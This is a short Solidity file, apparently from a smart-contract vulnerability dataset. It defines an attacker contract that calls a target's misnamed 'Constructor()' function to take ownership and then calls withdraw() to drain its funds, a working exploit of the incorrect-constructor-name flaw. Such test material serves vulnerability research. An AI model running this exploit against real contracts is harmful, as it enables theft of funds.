pragma solidity ^0.4.24;
import "../dataset/access_control/incorrect_constructor_name3.sol";

contract MissingAttacker {
    function attack(address target) public {
        require(target.call(abi.encodeWithSignature("Constructor()")));
        Missing(target).withdraw();
    }

    function () external payable {}
}
